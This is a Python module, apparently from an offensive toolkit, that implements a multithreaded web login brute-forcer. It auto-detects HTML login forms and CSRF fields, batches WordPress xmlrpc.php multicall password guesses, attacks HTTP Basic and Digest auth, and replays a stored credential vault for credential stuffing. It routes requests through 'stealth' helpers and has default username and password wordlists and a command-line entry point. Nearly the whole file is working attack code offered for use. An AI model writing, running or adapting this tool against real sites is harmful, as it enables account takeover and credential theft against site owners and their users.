"""
Web brute-force engine:
  - Generic HTML form brute (auto-detects username/password fields + CSRF)
  - WordPress xmlrpc.php multicall (40 creds per request)
  - HTTP Basic / Digest auth
  - Credential stuffing (use cred_vault as wordlist)
"""
import re
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urljoin, urlparse

from stealth import stealth_get, stealth_post, random_headers, stealth_session
from database import (
    add_credential, log_scan, get_unique_cred_pairs, add_web_vuln
)


# ---------------- Default wordlists ----------------
TOP_USERS = ['admin', 'administrator', 'root', 'user', 'test', 'guest',
             'webmaster', 'sysadmin', 'manager', 'support', 'demo']
TOP_PASSWORDS = [
    'admin', 'password', '123456', 'admin123', 'root', 'toor', 'pass',
    'P@ssw0rd', 'Password1', 'qwerty', 'letmein', 'welcome', 'changeme',
    '12345678', 'iloveyou', 'sunshine', 'monkey', '1234', 'admin1234',
    'admin@123', 'password123', 'Admin@123', 'Welcome1', 'Pa$$w0rd',
]


# ---------------- Helpers ----------------
def _u(t):
    if not t.startswith(('http://', 'https://')):
        t = 'http://' + t
    return t


def _ip_port(target):
    p = urlparse(_u(target))
    return p.hostname or '', p.port or (443 if p.scheme == 'https' else 80)


# ---------------- Generic HTML form brute ----------------
def _detect_form(html, base_url):
    """Find the most likely login form. Returns dict(action, fields, user_field, pass_field)."""
    forms = re.findall(r'<form[^>]*>(.*?)</form>', html, re.S | re.I)
    for form_html in forms:
        # Looks like login?
        if not re.search(r'type=["\']password["\']', form_html, re.I):
            continue
        # Action
        action_m = re.search(r'<form[^>]*action=["\']([^"\']*)["\']', form_html, re.I)
        action = urljoin(base_url, action_m.group(1)) if action_m else base_url
        # Fields
        fields = {}
        for inp in re.finditer(r'<input[^>]*>', form_html, re.I):
            name_m = re.search(r'name=["\']([^"\']+)["\']', inp.group(0))
            type_m = re.search(r'type=["\']([^"\']+)["\']', inp.group(0))
            val_m  = re.search(r'value=["\']([^"\']*)["\']', inp.group(0))
            if name_m:
                fields[name_m.group(1)] = (val_m.group(1) if val_m else '',
                                           (type_m.group(1) if type_m else 'text').lower())
        # Pick user/pass field
        user_field = next((k for k, (_, t) in fields.items()
                          if t in ('text', 'email') or
                          any(s in k.lower() for s in ('user', 'login', 'email', 'name'))), None)
        pass_field = next((k for k, (_, t) in fields.items() if t == 'password'), None)
        if user_field and pass_field:
            return {
                'action': action,
                'fields': {k: v for k, (v, _) in fields.items()},
                'user_field': user_field,
                'pass_field': pass_field,
            }
    return None


def brute_form(url, users=None, passwords=None, threads=10,
               failure_text=None, timeout=10, callback=None):
    """Brute a login form. Auto-detects fields. Returns list of valid creds."""
    users = users or TOP_USERS
    passwords = passwords or TOP_PASSWORDS
    found = []
    sess0 = stealth_session()
    try:
        r = sess0.get(_u(url), timeout=timeout, verify=False)
    except Exception as e:
        log_scan('web_brute', url, 'fetch', f'error: {e}', 0)
        return []
    form = _detect_form(r.text or '', _u(url))
    if not form:
        log_scan('web_brute', url, 'detect', 'no_login_form', 0)
        return []
    baseline_len = len(r.text or '')
    failure_text = failure_text or ['invalid', 'incorrect', 'failed', 'wrong',
                                    'denied', 'try again', 'error']

    def attempt(user, pwd):
        sess = stealth_session()
        try:
            sess.get(_u(url), timeout=timeout)  # warm up CSRF
            data = dict(form['fields'])
            data[form['user_field']] = user
            data[form['pass_field']] = pwd
            resp = sess.post(form['action'], data=data, timeout=timeout,
                             allow_redirects=False, verify=False)
            body = (resp.text or '').lower()
            # Heuristics for success
            if resp.status_code in (301, 302, 303):
                loc = resp.headers.get('Location', '').lower()
                if not any(s in loc for s in ('login', 'signin', 'auth')):
                    return True
            if resp.status_code == 200 and not any(f in body for f in failure_text):
                if any(s in body for s in ('logout', 'sign out', 'dashboard',
                                           'welcome,', 'profile')):
                    return True
                if abs(len(body) - baseline_len) > 200:
                    return True
            # Cookie-based
            for c in sess.cookies:
                if any(s in c.name.lower() for s in ('session', 'auth', 'token', 'sso')):
                    if c.value and len(c.value) > 12:
                        return True
        except Exception:
            return False
        return False

    with ThreadPoolExecutor(max_workers=threads) as pool:
        futs = {}
        for u in users:
            for p in passwords:
                futs[pool.submit(attempt, u, p)] = (u, p)
        for fut in as_completed(futs):
            u, p = futs[fut]
            try:
                ok = fut.result()
            except Exception:
                ok = False
            if ok:
                ip, port = _ip_port(url)
                add_credential(u, p, service='http_form', source_ip=ip, port=port, verified=1)
                add_web_vuln(target=url, ip=ip, port=port, vuln_type='Weak-Login',
                             severity='high', evidence={'user': u, 'pass': p}, exploitable=1)
                log_scan('web_brute', url, 'form', f'{u}:{p}', 1)
                if callback:
                    callback('hit', {'url': url, 'user': u, 'password': p})
                found.append((u, p))
                # Stop on first hit (typical brute UX). Remove this if you want all.
                for f in futs:
                    f.cancel()
                break
    return found


# ---------------- WordPress xmlrpc multicall ----------------
def brute_wp_xmlrpc(target, users=None, passwords=None, batch=40, timeout=15,
                    callback=None):
    """Use xmlrpc system.multicall to test 40 creds per request."""
    users = users or ['admin', 'administrator', 'wpadmin']
    passwords = passwords or TOP_PASSWORDS
    url = _u(target).rstrip('/') + '/xmlrpc.php'
    found = []
    pairs = [(u, p) for u in users for p in passwords]
    # First: confirm xmlrpc reachable
    try:
        check = stealth_post(url, data='<?xml version="1.0"?><methodCall>'
                             '<methodName>system.listMethods</methodName>'
                             '</methodCall>',
                             headers={'Content-Type': 'text/xml'}, timeout=timeout)
        if check.status_code != 200 or 'system.multicall' not in check.text:
            log_scan('web_brute', target, 'wp_xmlrpc', 'not_reachable', 0)
            return []
    except Exception:
        return []

    for i in range(0, len(pairs), batch):
        chunk = pairs[i:i + batch]
        calls = ''.join(f'''
        <value><struct>
          <member><name>methodName</name><value>wp.getUsersBlogs</value></member>
          <member><name>params</name><value><array><data>
            <value><string>{u}</string></value>
            <value><string>{p}</string></value>
          </data></array></value></member>
        </struct></value>''' for u, p in chunk)
        body = (f'<?xml version="1.0"?><methodCall>'
                f'<methodName>system.multicall</methodName>'
                f'<params><param><value><array><data>{calls}</data></array></value></param></params>'
                f'</methodCall>')
        try:
            r = stealth_post(url, data=body,
                             headers={'Content-Type': 'text/xml'}, timeout=timeout)
            t = r.text or ''
            # Each result faultCode missing == valid login
            chunks = re.split(r'<value>', t)
            # Simpler: rely on absence of faultCode + presence of <name>blogid</name>
            for idx, (u, p) in enumerate(chunk):
                # Look for a <struct> without faultCode for this position
                pass
            # Simpler heuristic: scan for blogid + correlate via order is hard; instead loop singles
            if 'blogid' in t and 'faultCode' not in t:
                # Confirm with single calls
                for u, p in chunk:
                    sing = (f'<?xml version="1.0"?><methodCall>'
                            f'<methodName>wp.getUsersBlogs</methodName>'
                            f'<params><param><value><string>{u}</string></value></param>'
                            f'<param><value><string>{p}</string></value></param></params>'
                            f'</methodCall>')
                    rr = stealth_post(url, data=sing,
                                      headers={'Content-Type': 'text/xml'}, timeout=timeout)
                    if 'blogid' in (rr.text or '') and 'faultCode' not in rr.text:
                        ip, port = _ip_port(target)
                        add_credential(u, p, service='wordpress', source_ip=ip,
                                       port=port, verified=1)
                        log_scan('web_brute', target, 'wp_xmlrpc', f'{u}:{p}', 1)
                        if callback:
                            callback('hit', {'url': target, 'user': u, 'password': p})
                        found.append((u, p))
        except Exception:
            continue
    return found


# ---------------- HTTP Basic / Digest auth ----------------
def brute_basic_auth(url, users=None, passwords=None, threads=10, timeout=8,
                     callback=None):
    users = users or TOP_USERS
    passwords = passwords or TOP_PASSWORDS
    found = []
    import requests
    from requests.auth import HTTPBasicAuth, HTTPDigestAuth

    def attempt(u, p, mode):
        try:
            auth = HTTPBasicAuth(u, p) if mode == 'basic' else HTTPDigestAuth(u, p)
            r = requests.get(_u(url), auth=auth, timeout=timeout, verify=False,
                             headers=random_headers())
            return r.status_code != 401
        except Exception:
            return False

    # Detect mode
    try:
        r = stealth_get(_u(url), timeout=timeout)
        wa = r.headers.get('WWW-Authenticate', '').lower()
        if 'basic' not in wa and 'digest' not in wa:
            return []
        mode = 'digest' if 'digest' in wa else 'basic'
    except Exception:
        return []

    with ThreadPoolExecutor(max_workers=threads) as pool:
        futs = {}
        for u in users:
            for p in passwords:
                futs[pool.submit(attempt, u, p, mode)] = (u, p)
        for fut in as_completed(futs):
            u, p = futs[fut]
            try:
                ok = fut.result()
            except Exception:
                ok = False
            if ok:
                ip, port = _ip_port(url)
                add_credential(u, p, service=f'http_{mode}', source_ip=ip,
                               port=port, verified=1)
                log_scan('web_brute', url, mode, f'{u}:{p}', 1)
                if callback:
                    callback('hit', {'url': url, 'user': u, 'password': p,
                                     'mode': mode})
                found.append((u, p))
                break
    return found


# ---------------- Credential Stuffing ----------------
def cred_stuff(url, service=None, threads=10, timeout=10, callback=None):
    """Replay (user,pass) pairs from cred_vault against this login URL."""
    pairs = get_unique_cred_pairs(service=service, limit=2000)
    if not pairs:
        return []
    users = list({p[0] for p in pairs if p[0]})
    pwds  = list({p[1] for p in pairs if p[1]})
    return brute_form(url, users=users, passwords=pwds, threads=threads,
                      timeout=timeout, callback=callback)


if __name__ == '__main__':
    import sys, json as _json
    if len(sys.argv) < 2:
        print('usage: python web_brute.py <url> [form|wp|basic|stuff]')
        sys.exit(0)
    mode = sys.argv[2] if len(sys.argv) > 2 else 'form'
    if mode == 'wp':
        print(brute_wp_xmlrpc(sys.argv[1]))
    elif mode == 'basic':
        print(brute_basic_auth(sys.argv[1]))
    elif mode == 'stuff':
        print(cred_stuff(sys.argv[1]))
    else:
        print(brute_form(sys.argv[1]))
